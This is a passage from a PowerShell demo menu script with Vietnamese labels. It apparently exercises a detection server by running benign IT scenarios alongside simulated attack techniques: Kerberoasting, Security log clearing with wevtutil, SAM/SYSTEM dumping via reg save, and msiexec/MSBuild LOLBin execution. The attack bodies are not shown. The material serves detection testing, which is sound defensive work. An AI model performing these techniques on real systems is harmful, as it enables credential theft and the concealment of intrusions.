    Write-Host '  [13] Demo 13: Lanh tinh: IT tao tai khoan nhan vien moi' -ForegroundColor Green
    Write-Host '  [14] Demo 14: Lanh tinh: Thu muc chia se noi bo & sao luu' -ForegroundColor Green
    Write-Host '  [15] Demo 15: Kerberoasting - do SPN (T1558.003)' -ForegroundColor Yellow
    Write-Host '  [16] Demo 16: Xoa nhat ky Security - wevtutil (T1070.001)' -ForegroundColor Yellow
    Write-Host '  [17] Demo 17: Dump SAM/SYSTEM bang reg save (T1003.002)' -ForegroundColor Yellow
    Write-Host '  [18] Demo 18: LOLBin: msiexec URL ngoai & MSBuild (T1218)' -ForegroundColor Yellow
    Write-Host '  ----------------------------------------------------------------------------' -ForegroundColor DarkGray
    Write-Host '  [A]  Kiem tra va Kich hoat Audit Policy Windows' -ForegroundColor Cyan
    Write-Host '  [Q]  Thoat' -ForegroundColor Gray
    Write-Host '==============================================================================' -ForegroundColor Cyan
    $choice = Read-Host 'Nhap lua chon cua ban [0-18, A, Q] (Mac dinh: 6)'
    if (-not $choice) { $choice = "6" }
    return $choice
}

# Ghi nho cac ket luan da co tren Server de chi in ket luan MOI cua lan demo nay
$snap = Get-ServerAnalyses
if ($snap) { $script:Seen = @($snap | ForEach-Object { $_.id }) }

if ($Demo) {
    switch ($Demo) {
        "0" { Run-Demo0; exit }
        "1" { Run-Demo1; exit }
        "2" { Run-Demo2; exit }
        "3" { Run-Demo3; exit }
        "4" { Run-Demo4; exit }
        "5" { Run-Demo5; exit }
        "6" { Run-Demo6; exit }
        "7" { Run-Demo7; exit }
        "8" { Run-Demo8; exit }
        "9" { Run-Demo9; exit }
        "10" { Run-Demo10; exit }
        "11" { Run-Demo11; exit }
        "12" { Run-Demo12; exit }
        "13" { Run-Demo13; exit }
        "14" { Run-Demo14; exit }
        "15" { Run-Demo15; exit }
        "16" { Run-Demo16; exit }
        "17" { Run-Demo17; exit }
        "18" { Run-Demo18; exit }
        "all" { Run-Demo6; exit }
    }
}

if ($All) {
    Run-Demo6
    exit
}

while ($true) {
    $c = Show-Menu
    switch ($c.ToUpper()) {
        "0" { Run-Demo0; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "1" { Run-Demo1; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "2" { Run-Demo2; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "3" { Run-Demo3; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "4" { Run-Demo4; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "5" { Run-Demo5; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "6" { Run-Demo6; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "7" { Run-Demo7; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "8" { Run-Demo8; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "9" { Run-Demo9; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "10" { Run-Demo10; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "11" { Run-Demo11; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "12" { Run-Demo12; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "13" { Run-Demo13; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "14" { Run-Demo14; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "15" { Run-Demo15; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "16" { Run-Demo16; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "17" { Run-Demo17; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "18" { Run-Demo18; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "A" { Ensure-AuditPolicies; Write-Host "`nNhan Enter de ve menu..."; Read-Host }
        "Q" { Write-Host "`nTam biet!"; exit }
        default { Write-Host "`nLua chon khong hop le!"; Start-Sleep -Seconds 1 }
    }
}
